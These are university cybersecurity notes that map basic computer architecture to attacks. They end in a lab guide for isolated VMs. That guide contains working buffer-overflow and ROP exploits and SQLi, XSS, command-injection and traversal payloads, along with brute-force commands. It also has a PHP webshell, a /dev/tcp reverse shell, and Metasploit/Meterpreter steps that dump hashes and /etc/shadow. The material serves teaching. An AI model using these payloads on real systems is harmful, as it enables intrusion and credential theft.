# Computer Architecture — Cybersecurity Student Notes

### Based on Gate Smashers: Basic Computer Architecture

**Department:** Cybersecurity | **Level:** University | **Perspective:** Defensive & Offensive Security

---

## Table of Contents

1. [Basic Computer Architecture Overview](#1-basic-computer-architecture-overview)
2. [Memory Unit](#2-memory-unit)
3. [Registers & Their Roles](#3-registers--their-roles)
4. [Common Bus System](#4-common-bus-system)
5. [ALU — Adder & Logic Unit](#5-alu--adder--logic-unit)
6. [Control Unit](#6-control-unit)
7. [Instruction Execution Flow (Single Address)](#7-instruction-execution-flow-single-address)
8. [Cybersecurity Perspective on Each Component](#8-cybersecurity-perspective-on-each-component)
9. [Attack Techniques Mapped to Architecture](#9-attack-techniques-mapped-to-architecture)
10. [Practical Lab Guide](#10-practical-lab-guide)
    - [Lab 1: Memory & Buffer Overflow](#lab-1-memory--buffer-overflow-attacks)
    - [Lab 2: Register & Stack Exploitation](#lab-2-register--stack-exploitation)
    - [Lab 3: Web Application Attacks](#lab-3-web-application-attacks-on-your-own-websites)
    - [Lab 4: Metasploitable2 Exploitation](#lab-4-metasploitable2-exploitation-lab)
11. [Hat Hacking Techniques](#11-hat-hacking-techniques-overview)
12. [Tools Reference](#12-tools-reference)

---

## 1. Basic Computer Architecture Overview

### What Is a Basic Computer?

A basic computer is a simplified model that demonstrates how real computers operate at the hardware level. It includes:

- A **memory unit** to store data and instructions
- A set of **registers** for fast temporary storage
- A **common bus** to transfer data between components
- An **ALU (Arithmetic Logic Unit)** to process data
- A **control unit** to orchestrate operations

### Von Neumann Architecture (Stored Program Concept)

The basic computer follows **Von Neumann's architecture** where:

- **Data and instructions share the same memory**
- Instructions are fetched, decoded, and executed sequentially
- The CPU fetches one instruction at a time using the Program Counter

```
┌─────────────────────────────────────────────────┐
│                  BASIC COMPUTER                  │
│                                                 │
│  ┌──────────┐     ┌──────────────────────────┐  │
│  │  INPUT   │     │       MEMORY UNIT        │  │
│  │ REGISTER │     │    4096 × 16-bit slots   │  │
│  └────┬─────┘     └────────────┬─────────────┘  │
│       │                        │                │
│  ─────┼────────────────────────┼──────────────  │
│            16-BIT COMMON BUS                    │
│  ─────┬────────────────────────┬──────────────  │
│       │                        │                │
│  ┌────┴─────┐           ┌──────┴──────┐         │
│  │  ADDR    │           │  DATA REG   │         │
│  │ REGISTER │           │    (DR)     │         │
│  └──────────┘           └──────┬──────┘         │
│  ┌──────────┐                  │                │
│  │PROG CTR  │           ┌──────┴──────┐         │
│  │   (PC)   │           │  ADDER/ALU  │         │
│  └──────────┘           └──────┬──────┘         │
│  ┌──────────┐                  │                │
│  │INSTR REG │           ┌──────┴──────┐         │
│  │   (IR)   │           │ACCUMULATOR  │──► E    │
│  └──────────┘           └─────────────┘  (carry)│
│  ┌──────────┐                                   │
│  │  TEMP    │    ┌─────────────┐                │
│  │ REGISTER │    │   OUTPUT    │──► OUTPUT      │
│  └──────────┘    │  REGISTER   │    DEVICES     │
│                  └─────────────┘                │
└─────────────────────────────────────────────────┘
```

> **Cybersecurity Note:** Understanding Von Neumann architecture is foundational because many critical vulnerabilities — like **buffer overflows**, **code injection**, and **return-oriented programming (ROP)** — exist precisely because code and data share the same memory space.

---

## 2. Memory Unit

### Specifications (Basic Computer)

| Property          | Value   | Meaning                     |
| ----------------- | ------- | --------------------------- |
| Number of slots   | 4096    | 2^12 locations              |
| Bits per slot     | 16 bits | 2 bytes per location        |
| Address bus width | 12 bits | Can address 0–4095          |
| Data bus width    | 16 bits | Transfers 16 bits at a time |

### How Addressing Works

- 4096 = 2^12, so **12-bit addresses** are needed
- Each address points to one 16-bit memory slot
- When the address is placed on the 16-bit bus, the upper 4 bits are padded with `0000`

```
16-bit bus carrying a 12-bit address:
┌────┬────┬────┬────┬─────────────────────────────┐
│ 0  │ 0  │ 0  │ 0  │   12-bit address (0–4095)   │
└────┴────┴────┴────┴─────────────────────────────┘
  MSB padding (4 bits)       LSB (12 bits)
```

### Memory Operations

| Signal      | Action                                          |
| ----------- | ----------------------------------------------- |
| `READ = 1`  | Fetch data from the addressed slot onto the bus |
| `WRITE = 1` | Store data from the bus into the addressed slot |

### Memory and Decoder

Inside the memory unit, a **decoder** takes the 12-bit address and activates exactly one of 4096 memory slots — this is how the CPU "reaches" a specific memory location.

---

### Cybersecurity Relevance: Memory

#### Memory Layout in Real Systems (x86/x64 Linux)

```
High addresses
┌──────────────────┐
│      Stack       │  ← grows downward; holds local vars, return addresses
├──────────────────┤
│       ...        │
├──────────────────┤
│      Heap        │  ← grows upward; dynamic allocations (malloc)
├──────────────────┤
│  BSS Segment     │  ← uninitialized global variables
├──────────────────┤
│  Data Segment    │  ← initialized global variables
├──────────────────┤
│  Text Segment    │  ← executable code (READ-ONLY ideally)
└──────────────────┘
Low addresses
```

#### Key Attacks Stemming from Memory Architecture

| Attack                         | Root Cause in Architecture                    |
| ------------------------------ | --------------------------------------------- |
| **Buffer Overflow**            | No bounds checking on memory writes           |
| **Heap Spray**                 | Predictable heap memory layout                |
| **Use-After-Free**             | Freed memory still accessible                 |
| **Format String**              | Uncontrolled memory read/write via `%n`, `%x` |
| **Code Injection (Shellcode)** | Data memory is executable (no NX bit)         |

---

## 3. Registers & Their Roles

### All Registers in the Basic Computer

#### Address Register (AR) — 12 bits

- Holds the **memory address** to be accessed
- Directly connected to the memory unit via the address bus
- **Cannot be selected to put data on the bus** — it's input-only from the bus
- **Cybersecurity:** The value in AR determines which memory location the CPU reads/writes. Overwriting return addresses on the stack effectively hijacks where AR points next.

#### Program Counter (PC) — 12 bits

- Holds the **address of the NEXT instruction** to be executed
- Automatically increments after each fetch
- Select line value: `010`
- **Cybersecurity:** This is the most critical register from an attacker's perspective. Control the PC = control the program. This is the goal of:
  - Stack-based buffer overflows (overwrite return address → PC)
  - ROP chains
  - Jump-oriented programming (JOP)

#### Data Register (DR) — 16 bits

- Holds **data fetched from memory** before it goes to the ALU
- Acts as the intermediary between memory and the ALU/Accumulator
- **Cybersecurity:** In side-channel attacks, monitoring data flowing through DR-equivalent registers can leak sensitive information (e.g., cryptographic keys).

#### Accumulator (AC) — 16 bits

- Main working register — **stores intermediate results of ALU operations**
- Most arithmetic and logic results end up here
- Select line value: `100`
- Also has an extra bit `E` (extended/carry bit) stored in a flip-flop
- **Cybersecurity:** Integer overflow vulnerabilities occur when AC cannot hold a result that exceeds 16 bits — the carry bit (E) is lost or mishandled, causing incorrect program behavior.

#### Input Register (INPR) — 16 bits

- Receives data from **input devices** (keyboard, etc.)
- NOT connected to the bus output side — only receives
- **Cybersecurity:** Input registers are the first contact point for user data. All injection attacks (SQLi, XSS, command injection) conceptually originate from untrusted data entering here.

#### Instruction Register (IR) — 16 bits

- Holds the **current instruction being executed**
- The control unit decodes IR to determine what operation to perform
- **Cybersecurity:** In fault injection attacks (physical hardware attacks), corrupting the IR causes the CPU to execute unintended instructions.

#### Temporary Register (TR) — 16 bits

- Temporary storage for intermediate values
- Select line value: `110`
- **Cybersecurity:** Sensitive data (encryption keys, passwords) stored in temp registers can be leaked via cold boot attacks (dumping RAM contents after power-off).

#### Output Register (OUTR) — 16 bits

- Sends data to **output devices** (monitor, printer)
- NOT connected to bus output — only loads from bus
- **Cybersecurity:** Data exfiltration attacks aim to redirect output to attacker-controlled channels rather than legitimate output devices.

### Register Control Signals

Every register has three control signals:

| Signal          | Action                                         |
| --------------- | ---------------------------------------------- |
| `LOAD = 1`      | Load data from the bus into the register       |
| `INCREMENT = 1` | Increment the register's value (e.g., PC += 1) |
| `CLEAR = 1`     | Reset the register to zero                     |

> All these signals are synchronized with a **common clock** — operations happen at clock edges.

---

## 4. Common Bus System

### How the Bus Works

The **16-bit common bus** connects all components. Only one component can put data on the bus at a time — selected by 3-bit select lines (S2, S1, S0).

### Select Line Encoding (8×1 Multiplexer)

| Select (S2 S1 S0) | Source onto Bus         |
| ----------------- | ----------------------- |
| `000`             | Reserved / None         |
| `001`             | Memory Unit             |
| `010`             | Program Counter (PC)    |
| `011`             | Address Register (AR)   |
| `100`             | Accumulator (AC)        |
| `101`             | Data Register (DR)      |
| `110`             | Temporary Register (TR) |
| `111`             | Memory Unit (READ)      |

### Why an 8×1 Multiplexer?

- 7 components to select from → need at least 3 select bits (2^3 = 8)
- 8×1 MUX used; one slot (`000`) is reserved for future expansion

### Bus Types in Real Systems

| Bus             | Purpose                                              |
| --------------- | ---------------------------------------------------- |
| **Data Bus**    | Transfer actual data (bidirectional)                 |
| **Address Bus** | Send memory addresses (unidirectional, CPU → Memory) |
| **Control Bus** | Send control signals like READ, WRITE, CLOCK         |

### Cybersecurity Relevance: Bus System

| Attack Type                            | Bus Target                                          |
| -------------------------------------- | --------------------------------------------------- |
| **Bus snooping / Eavesdropping**       | Data bus — capturing unencrypted data in transit    |
| **DMA attacks (Direct Memory Access)** | Bypassing CPU entirely to read/write memory via bus |
| **Thunderspy / PCILeech**              | Exploiting DMA over Thunderbolt/PCI-e to dump RAM   |
| **Cold Boot Attack**                   | Freezing RAM and reading its contents directly      |

> **Thunderspy (2020):** Physical access to a Thunderbolt port allows DMA attacks that bypass even BitLocker encryption and login screens — all because the bus allows direct memory access without CPU mediation.

---

## 5. ALU — Adder & Logic Unit

### Structure in Basic Computer

In this simplified model, the ALU is represented as:

- An **Adder** (for arithmetic)
- A **Logic unit** (for AND, OR, NOT, etc.)
- An **E flip-flop** (for carry/extended bit)

### How Data Flows Through ALU

```
DR (Data Register)
       │
       ▼
  ┌─────────┐
  │  ADDER  │ ◄─── Accumulator (AC)
  └────┬────┘
       │
       ▼
  Accumulator (AC)   [result stored here]
       │
       ▼
  E (carry flip-flop)  [overflow stored here]
```

### Cybersecurity Relevance: ALU

#### Integer Overflow

When the ALU produces a result larger than the register can hold:

```c
// C example - classic integer overflow
uint16_t a = 65535;  // max 16-bit value
uint16_t b = 1;
uint16_t result = a + b;  // result = 0 (overflow!) not 65536
```

**Real vulnerability:** CVE-2002-0639 (OpenSSH integer overflow leading to heap corruption)

#### Timing Side Channels

ALU operations take measurable time. An attacker can:

1. Measure how long a comparison takes
2. Infer secret values (e.g., RSA private keys)
3. This is the basis of **timing attacks** against cryptographic implementations

---

## 6. Control Unit

### Role

The **Control Unit (CU)** is the "brain" that:

- Decodes instructions from the Instruction Register (IR)
- Generates all timing and control signals (LOAD, INCREMENT, CLEAR)
- Tells the bus which select lines to activate
- Sequences the fetch → decode → execute cycle

### Fetch-Decode-Execute Cycle

```
┌─────────────────────────────────────────┐
│           INSTRUCTION CYCLE             │
│                                         │
│  ┌────────┐   ┌────────┐   ┌─────────┐ │
│  │ FETCH  │──►│ DECODE │──►│ EXECUTE │ │
│  └────────┘   └────────┘   └─────────┘ │
│       ▲                         │       │
│       └─────────────────────────┘       │
└─────────────────────────────────────────┘
```

| Phase       | What Happens                                        |
| ----------- | --------------------------------------------------- |
| **Fetch**   | PC → AR → Memory → IR (get instruction)             |
| **Decode**  | Control unit reads IR, figures out what to do       |
| **Execute** | Control unit sends signals to perform the operation |

### Cybersecurity Relevance: Control Unit

| Attack              | Concept                                                                                                                                   |
| ------------------- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| **Spectre (2018)**  | Exploits speculative execution in the control unit — CPU pre-executes instructions before knowing if they're needed, leaving cache traces |
| **Meltdown (2018)** | Control unit allows out-of-order execution to read kernel memory before permission checks complete                                        |
| **Fault Injection** | Voltage/clock glitching to corrupt control unit signals and bypass security checks                                                        |
| **Rowhammer**       | Repeated memory reads cause bit flips in adjacent cells — bypasses access controls at hardware level                                      |

> **Spectre and Meltdown** affected virtually every modern processor. They exist because of optimizations in the control unit (speculative + out-of-order execution) that were designed for speed but created information leaks.

---

## 7. Instruction Execution Flow (Single Address)

### What Is Single-Address Instruction?

In a single-address (1-address) instruction format:

- The instruction contains: **opcode + one operand address**
- The second operand is always implicitly the **Accumulator**

```
┌──────────────┬───────────────────────────┐
│   OPCODE     │     OPERAND ADDRESS       │
│   (4 bits)   │        (12 bits)          │
└──────────────┴───────────────────────────┘
```

### Example Program: (A + B) × (C + D)

```
LOAD  A       ; AC ← Memory[A]
ADD   B       ; AC ← AC + Memory[B]    (AC now holds A+B)
STORE T       ; Memory[T] ← AC         (save A+B to temp)
LOAD  C       ; AC ← Memory[C]
ADD   D       ; AC ← AC + Memory[D]    (AC now holds C+D)
MUL   T       ; AC ← AC × Memory[T]   (AC = (C+D) × (A+B))
STORE result  ; Memory[result] ← AC
```

### Step-by-Step Data Flow for `LOAD A`

```
Step 1: PC → Bus (select = 010) → AR loaded (AR = address of LOAD A instruction)
Step 2: AR → Memory (via address bus) → Memory READ
Step 3: Memory → Bus (select = 111) → IR loaded (IR = "LOAD A" instruction)
Step 4: PC incremented (PC = PC + 1, ready for next instruction)
Step 5: Decode IR → extract address of A
Step 6: Address of A → AR
Step 7: AR → Memory (address bus) → Memory READ
Step 8: Memory[A] → Bus (select = 111) → DR loaded
Step 9: DR → ALU → AC (Accumulator now holds value of A)
```

### Step-by-Step for `ADD B`

```
Step 1: PC → AR → Memory READ → IR = "ADD B" instruction
Step 2: PC incremented
Step 3: Decode IR → extract address of B
Step 4: Address of B → AR → Memory READ
Step 5: Memory[B] → Bus → DR
Step 6: ALU: AC + DR → AC   (AC = A + B)
```

### Step-by-Step for `STORE T`

```
Step 1: PC → AR → Memory READ → IR = "STORE T"
Step 2: AC → Bus (select = 100) → TR loaded (temporary save of A+B)
Step 3: Address of T → AR
Step 4: TR → Bus → Memory WRITE at address T
```

---

## 8. Cybersecurity Perspective on Each Component

### Memory Security

| Concept                 | Description                                        | Attack Exploiting It                        |
| ----------------------- | -------------------------------------------------- | ------------------------------------------- |
| **NX bit (No Execute)** | Mark memory regions as non-executable              | Bypassed by ROP attacks                     |
| **ASLR**                | Randomize memory addresses at runtime              | Bypassed by memory leaks, heap spraying     |
| **Stack Canaries**      | Place sentinel values before return address        | Bypassed by format string bugs, brute force |
| **SMEP/SMAP**           | Prevent kernel from executing/accessing user space | Bypassed by kernel exploits                 |

### Register Security

| Register                      | Security Concern                         |
| ----------------------------- | ---------------------------------------- |
| **Program Counter (EIP/RIP)** | Primary target of control-flow hijacking |
| **Stack Pointer (ESP/RSP)**   | Target of stack pivot techniques         |
| **Base Pointer (EBP/RBP)**    | Used to locate saved return addresses    |
| **General Purpose Registers** | May hold keys, passwords temporarily     |

### Bus/Hardware Security

| Threat             | Description                                 |
| ------------------ | ------------------------------------------- |
| **DMA Attacks**    | Direct memory access bypasses CPU security  |
| **Bus Encryption** | Absence allows plaintext memory sniffing    |
| **Side Channel**   | Power consumption, EM emissions reveal data |

---

## 9. Attack Techniques Mapped to Architecture

### Stack-Based Buffer Overflow

**Architecture concept:** Stack memory grows downward; local variables stored before return address.

```
Normal stack frame:                After overflow:
┌────────────────┐                ┌────────────────┐
│ return address │                │  0xdeadbeef   │ ← overwritten!
├────────────────┤                ├────────────────┤
│   saved EBP   │                │   AAAAAAAAAA  │ ← overwritten
├────────────────┤                ├────────────────┤
│  local vars   │                │   AAAAAAAAAA  │
│  [buffer]     │                │   AAAAAAAAAA  │ ← buffer full
└────────────────┘                └────────────────┘
```

**Exploit flow:**

1. Send input larger than buffer
2. Overwrite saved EBP and return address
3. Return address now points to shellcode or ROP chain
4. PC (EIP/RIP) jumps to attacker-controlled location

---

### Return-Oriented Programming (ROP)

**Why it exists:** Modern systems have NX (non-executable stack), so you can't inject shellcode. Instead, chain existing code snippets ("gadgets") ending in `RET`.

```
ROP Chain:
[gadget1_addr][gadget2_addr][gadget3_addr][system_addr]["bash"]

Each gadget:
  pop rdi; ret      ← puts next stack value into RDI
  pop rsi; ret      ← puts next stack value into RSI
  ...
  system()          ← calls system("/bin/bash")
```

**Architecture link:** Abuses the fetch-decode-execute cycle by controlling what address PC fetches from next.

---

### Heap Overflow / Use-After-Free

**Architecture link:** Heap is dynamic memory allocated at runtime.

```c
char *buf = malloc(10);
strcpy(buf, "AAAAAAAAAAAAAAAAAAAAA");  // heap overflow
free(buf);
buf[0] = 'X';  // use-after-free — writing to freed memory
```

---

### Format String Vulnerability

**Architecture link:** Abuses how data is read from and written to memory addresses.

```c
// Vulnerable code:
printf(user_input);  // never do this

// Attacker input: "%x %x %x %x" → reads stack values
// Attacker input: "%n" → WRITES to memory (number of bytes printed)
```

---

### Side-Channel Attacks (Spectre/Meltdown)

**Architecture link:** CPU's speculative execution (optimization in control unit).

```
Spectre concept:
1. CPU speculatively executes: if (x < array_size) { y = array[x]; }
2. Even if x is out-of-bounds, CPU fetches array[x] and caches it
3. Attacker measures cache timing to determine what was accessed
4. Secret kernel memory inferred from timing differences
```

---

### Integer Overflow (ALU vulnerability)

```c
// 16-bit register vulnerability:
uint16_t size = user_input;         // attacker sends 65535
uint16_t buffer_size = size + 1;    // wraps to 0!
char *buf = malloc(buffer_size);    // allocates 0 bytes
memcpy(buf, data, size);            // copies 65535 bytes → overflow!
```

---

## 10. Practical Lab Guide

### Setup Requirements

| Component        | Tool/Software                        |
| ---------------- | ------------------------------------ |
| VM Platform      | VirtualBox or VMware                 |
| Target Machine 1 | Metasploitable2                      |
| Target Machine 2 | Your own web applications            |
| Attacker Machine | Kali Linux                           |
| Network          | Host-Only or NAT Network (isolated!) |

> **IMPORTANT:** Always perform these labs on **isolated networks** (host-only or NAT). Never run these tools against systems you don't own or don't have explicit written permission to test.

---

### Lab 1: Memory & Buffer Overflow Attacks

#### 1.1 — Understand Stack Layout with GDB

**Goal:** Visualize how registers and memory work during execution

```bash
# Install on Kali / your system
sudo apt install gdb gdb-peda

# Compile a vulnerable program (disable protections for learning)
cat > vuln.c << 'EOF'
#include <stdio.h>
#include <string.h>

void secret() {
    printf("You reached the secret function!\n");
}

void vulnerable(char *input) {
    char buffer[64];
    strcpy(buffer, input);  // no bounds check
    printf("You entered: %s\n", buffer);
}

int main(int argc, char *argv[]) {
    if (argc > 1)
        vulnerable(argv[1]);
    return 0;
}
EOF

# Compile WITHOUT protections (for learning only)
gcc -o vuln vuln.c \
    -fno-stack-protector \
    -no-pie \
    -z execstack \
    -m32

# Debug with GDB + PEDA
gdb ./vuln
```

```gdb
# Inside GDB:
(gdb) info registers          # see all register values
(gdb) x/20x $esp              # examine 20 hex words at stack pointer
(gdb) disas vulnerable        # disassemble the function
(gdb) break *vulnerable       # set breakpoint
(gdb) run AAAA                # run with input
(gdb) stepi                   # step one instruction
```

#### 1.2 — Find Buffer Overflow Offset

```bash
# Generate a cyclic pattern (install pwntools first)
pip install pwntools

python3 -c "
from pwn import *
pattern = cyclic(200)
print(pattern)
" > pattern.txt

# Run with pattern
gdb ./vuln
(gdb) run $(cat pattern.txt)

# When it crashes, find offset:
(gdb) x/wx $eip    # note the value
# then: cyclic_find(0x61616161)  # find offset
```

#### 1.3 — Exploit the Buffer Overflow

```python
# exploit.py
from pwn import *

# Start the process
p = process(['./vuln'])

# Find address of secret() function
# In GDB: p secret  OR  objdump -d ./vuln | grep secret
secret_addr = 0x080484b6  # replace with actual address from your binary

# Craft payload:
# [64 bytes to fill buffer] + [4 bytes overwrite EBP] + [4 bytes = address of secret()]
payload = b'A' * 64      # fill buffer
payload += b'B' * 4      # overwrite saved EBP
payload += p32(secret_addr)  # overwrite return address (little-endian)

p.sendline(payload)
p.interactive()
```

#### 1.4 — Defenses to Test (on your own code)

```c
// Safe version using bounds-checked function:
void safe_function(char *input) {
    char buffer[64];
    strncpy(buffer, input, sizeof(buffer) - 1);  // bounded copy
    buffer[63] = '\0';  // ensure null termination
}

// Compile WITH protections:
gcc -o safe safe.c \
    -fstack-protector-all \    // stack canaries
    -pie                        // position independent (enables ASLR)
    -D_FORTIFY_SOURCE=2        // runtime bounds checking
```

---

### Lab 2: Register & Stack Exploitation

#### 2.1 — Examine CPU Registers During Execution

```bash
# Using strace to see system calls (observe data flow to OS)
strace ./vuln "hello"

# Using ltrace to see library calls
ltrace ./vuln "hello"

# Examine binary sections (data, text, bss — like our architecture diagram)
readelf -S vuln
objdump -d vuln     # disassemble — see fetch/decode/execute in assembly
```

#### 2.2 — ROP Chain Construction

```bash
# Find ROP gadgets in a binary
sudo apt install python3-ropper
ropper --file /bin/ls --search "pop rdi"

# Or use ROPgadget
pip install ROPgadget
ROPgadget --binary vuln --rop --badbytes 00

# Construct a ROP chain to call system("/bin/sh")
```

```python
# rop_exploit.py
from pwn import *

elf = ELF('./vuln')
rop = ROP(elf)

# Build ROP chain
rop.raw(rop.find_gadget(['pop rdi', 'ret'])[0])
rop.raw(next(elf.search(b'/bin/sh')))
rop.raw(elf.plt['system'])

payload = b'A' * 76 + rop.chain()
```

#### 2.3 — Format String Exploitation

```c
// vuln_fmt.c
#include <stdio.h>
int secret = 0xdeadbeef;  // secret value in memory
int main() {
    char buf[256];
    fgets(buf, sizeof(buf), stdin);
    printf(buf);  // VULNERABLE - user controls format string
    return 0;
}
```

```bash
gcc -o vuln_fmt vuln_fmt.c -fno-stack-protector -no-pie

# Read stack values
echo "%x %x %x %x %x" | ./vuln_fmt

# Read specific memory address
python3 -c "import sys; sys.stdout.buffer.write(b'\x??\x??\x??\x??' + b'%?$s')" | ./vuln_fmt

# Write to memory using %n
# Count written chars, use %n to write that count to an address
```

---

### Lab 3: Web Application Attacks (on Your Own Websites)

> Since you are a software engineer with your own websites, this section maps architecture concepts to web vulnerabilities.

#### 3.1 — Setup Your Testing Environment

```bash
# Run your web app in Docker (isolated)
docker run -d -p 8080:80 your-web-app

# Or use a local dev server
# Use Burp Suite Community as your proxy (MITM between browser and app)

# Burp Suite setup:
# 1. Open Burp Suite Community Edition
# 2. Proxy → Options → Listen on 127.0.0.1:8080
# 3. Browser → use proxy 127.0.0.1:8080
# 4. Install Burp CA cert in browser
```

#### 3.2 — SQL Injection (Abusing Input Register / Memory)

**Architecture link:** Input register (INPR) receives untrusted user data. In web apps, this is user input going directly into SQL queries without sanitization.

```sql
-- Your vulnerable web login (conceptual):
SELECT * FROM users WHERE username = '$input' AND password = '$pass';

-- Attacker input: ' OR '1'='1
-- Resulting query:
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = '';
-- '1'='1' is always true → bypasses authentication
```

```bash
# Test with sqlmap (on YOUR OWN application only)
sqlmap -u "http://localhost:8080/login" \
       --data "username=admin&password=test" \
       --dbs \
       --batch

# More aggressive:
sqlmap -u "http://localhost:8080/item?id=1" \
       --dump \
       --threads=5

# Test for blind SQLi:
sqlmap -u "http://localhost:8080/item?id=1" \
       --technique=B \
       --time-sec=3
```

**Defense (in your code):**

```php
// PHP - use prepared statements
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->execute([$username, $password]);

// Python - parameterized queries
cursor.execute("SELECT * FROM users WHERE username = %s AND password = %s", (username, password))
```

#### 3.3 — XSS (Cross-Site Scripting)

**Architecture link:** Output register sends data to the display. XSS is when attacker-controlled data reaches the output (browser rendering) without sanitization.

```bash
# Basic XSS test payloads to try on your own forms:
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
"><script>alert('XSS')</script>
'; alert('XSS');//

# Test with OWASP ZAP (open source)
# Or Burp Suite active scanner

# Stored XSS: inject in comment/profile field, see if it executes for other users
# Reflected XSS: inject in URL parameter, get victim to click link
# DOM XSS: JavaScript reads location.hash or similar and writes to DOM
```

**Defense:**

```javascript
// JavaScript - encode output
const safe = document.createElement('div');
safe.textContent = userInput;  // textContent escapes HTML
document.body.appendChild(safe);

// PHP
echo htmlspecialchars($userInput, ENT_QUOTES, 'UTF-8');

// Set Content Security Policy header
header("Content-Security-Policy: default-src 'self'; script-src 'self'");
```

#### 3.4 — Command Injection

**Architecture link:** ALU/Accumulator being fed untrusted data that gets executed as instructions.

```bash
# Vulnerable code (PHP):
$output = shell_exec("ping -c 1 " . $_GET['host']);

# Attacker input: 127.0.0.1; cat /etc/passwd
# Executed: ping -c 1 127.0.0.1; cat /etc/passwd

# Test on your own app:
curl "http://localhost:8080/ping?host=127.0.0.1;id"
curl "http://localhost:8080/ping?host=127.0.0.1|whoami"
curl "http://localhost:8080/ping?host=127.0.0.1%0Aid"  # newline bypass
```

**Defense:**

```php
// PHP - validate and escape
$host = escapeshellarg($_GET['host']);  // wraps in single quotes, escapes special chars
$output = shell_exec("ping -c 1 " . $host);

// Even better: use native functions
$output = gethostbyname($_GET['host']);  // no shell invoked
```

#### 3.5 — Directory Traversal

```bash
# Test path traversal on file endpoints
curl "http://localhost:8080/download?file=../../etc/passwd"
curl "http://localhost:8080/download?file=....//....//etc/passwd"  # filter bypass
curl "http://localhost:8080/download?file=%2e%2e%2f%2e%2e%2fetc/passwd"  # URL encoded

# Use Burp Suite Intruder with wordlist:
# SecLists/Fuzzing/LFI/*.txt
```

#### 3.6 — IDOR (Insecure Direct Object Reference)

```bash
# If your app has:
# GET /api/user/123/profile

# Try:
curl http://localhost:8080/api/user/124/profile  # access other user's data
curl http://localhost:8080/api/user/1/profile    # admin account?

# Test with Burp Suite repeater — change IDs manually
```

#### 3.7 — Authentication & Session Testing

```bash
# Session fixation test
# 1. Get a session ID before login
# 2. Login
# 3. Check if session ID changed (it should!)

# Brute force login (on your own app):
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
      http-post-form "localhost/login:username=^USER^&password=^PASS^:Invalid credentials"

# JWT token analysis (if your app uses JWT)
# Decode at jwt.io
# Look for: alg:none vulnerability, weak secret, expired tokens not rejected
```

---

### Lab 4: Metasploitable2 Exploitation Lab

#### 4.1 — Setup

```bash
# 1. Download Metasploitable2 from SourceForge
# 2. Import into VirtualBox/VMware
# 3. Set network to Host-Only
# 4. Boot Metasploitable2 — note its IP (usually 192.168.56.101)
# 5. Boot Kali Linux on same Host-Only network

# Verify connectivity:
ping 192.168.56.101
```

#### 4.2 — Reconnaissance (Information Gathering)

```bash
# Network scan — find open ports (like reading addresses from memory)
nmap -sV -sC -O 192.168.56.101 -oN scan_results.txt

# More aggressive scan:
nmap -A -T4 192.168.56.101

# Web service discovery:
nikto -h 192.168.56.101

# Directory enumeration:
gobuster dir -u http://192.168.56.101 \
             -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Web tech fingerprinting:
whatweb http://192.168.56.101
```

#### 4.3 — Exploitation with Metasploit Framework

**Architecture link:** Metasploit delivers payloads (shellcode) that execute in the target's registers and memory.

```bash
# Start Metasploit
msfconsole

# Exploit vsftpd 2.3.4 backdoor (FTP service on Metasploitable)
msf> use exploit/unix/ftp/vsftpd_234_backdoor
msf> set RHOSTS 192.168.56.101
msf> run
# This exploits a backdoor in the FTP daemon — opens shell on port 6200

# Exploit Samba vulnerability (MS08-067 equivalent on Linux)
msf> use exploit/multi/samba/usermap_script
msf> set RHOSTS 192.168.56.101
msf> set PAYLOAD cmd/unix/interact
msf> run

# After getting a shell:
# id            → who are we?
# uname -a      → kernel version
# cat /etc/passwd
# ls /home
```

#### 4.4 — Privilege Escalation

**Architecture link:** Privilege levels (user vs kernel mode) are enforced by CPU — these attacks bypass those protections.

```bash
# Once you have a low-priv shell on Metasploitable:

# Check sudo permissions
sudo -l

# Look for SUID binaries (run as owner, not caller)
find / -perm -4000 -type f 2>/dev/null

# Check for world-writable scripts run by root
ls -la /etc/cron*
cat /etc/crontab

# Kernel exploit check:
uname -r   # get kernel version
# Search for exploits: searchsploit linux kernel 2.6

# Local kernel exploit example (in Metasploit):
msf> use exploit/linux/local/dirty_cow
msf> set SESSION 1   # your session ID
msf> run
```

#### 4.5 — Web App Attacks on DVWA (Metasploitable includes DVWA)

```bash
# DVWA (Damn Vulnerable Web App) is at:
# http://192.168.56.101/dvwa

# Default creds: admin / password

# In DVWA, practice:
# 1. SQL Injection → Low/Medium/High security level
# 2. XSS Stored → inject in guestbook
# 3. File Upload → upload PHP webshell
# 4. Command Injection → inject OS commands
# 5. CSRF → forge requests from attacker page
# 6. File Inclusion (LFI/RFI)
```

#### 4.6 — Upload a PHP Webshell

```bash
# Create a simple PHP webshell:
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload to DVWA file upload module (low security)
# Then access:
curl "http://192.168.56.101/dvwa/hackable/uploads/shell.php?cmd=id"
curl "http://192.168.56.101/dvwa/hackable/uploads/shell.php?cmd=cat+/etc/passwd"

# Upgrade to interactive shell:
curl "http://192.168.56.101/dvwa/hackable/uploads/shell.php?cmd=bash+-i+>%26+/dev/tcp/192.168.56.1/4444+0>%261"

# On your Kali machine, listen first:
nc -lvnp 4444
```

#### 4.7 — Post Exploitation

```bash
# Maintain access with Meterpreter:
msf> use exploit/multi/handler
msf> set PAYLOAD linux/x86/meterpreter/reverse_tcp
msf> set LHOST 192.168.56.1  (your Kali IP)
msf> set LPORT 4444
msf> run

# Meterpreter commands:
meterpreter> sysinfo          # system information
meterpreter> hashdump         # dump password hashes (needs root)
meterpreter> upload file.txt  # upload file to target
meterpreter> download /etc/shadow  # download file from target
meterpreter> shell            # drop to OS shell
meterpreter> ps               # list processes
meterpreter> getsystem        # attempt privilege escalation
```

---

## 11. Hat Hacking Techniques Overview

### The Three Hats

| Hat           | Description                                               | Legality              | Tools Used                |
| ------------- | --------------------------------------------------------- | --------------------- | ------------------------- |
| **White Hat** | Authorized security testing, bug bounties, pen testing    | Legal (with contract) | All tools below           |
| **Gray Hat**  | Tests without permission but reports findings (no damage) | Legally ambiguous     | Same tools                |
| **Black Hat** | Malicious intent — steal data, damage systems             | Illegal               | Same tools, malicious use |

> The tools are neutral. **Authorization and intent** define the hat. As a student, you operate in **white hat** mode on your own systems and in **gray hat academic understanding** of techniques. Never test production systems without written permission.

### Penetration Testing Methodology (White Hat)

```
1. RECONNAISSANCE (Passive & Active)
   ├── Passive: OSINT, Shodan, Google Dorks, WHOIS
   └── Active: nmap, nikto, masscan

2. SCANNING & ENUMERATION
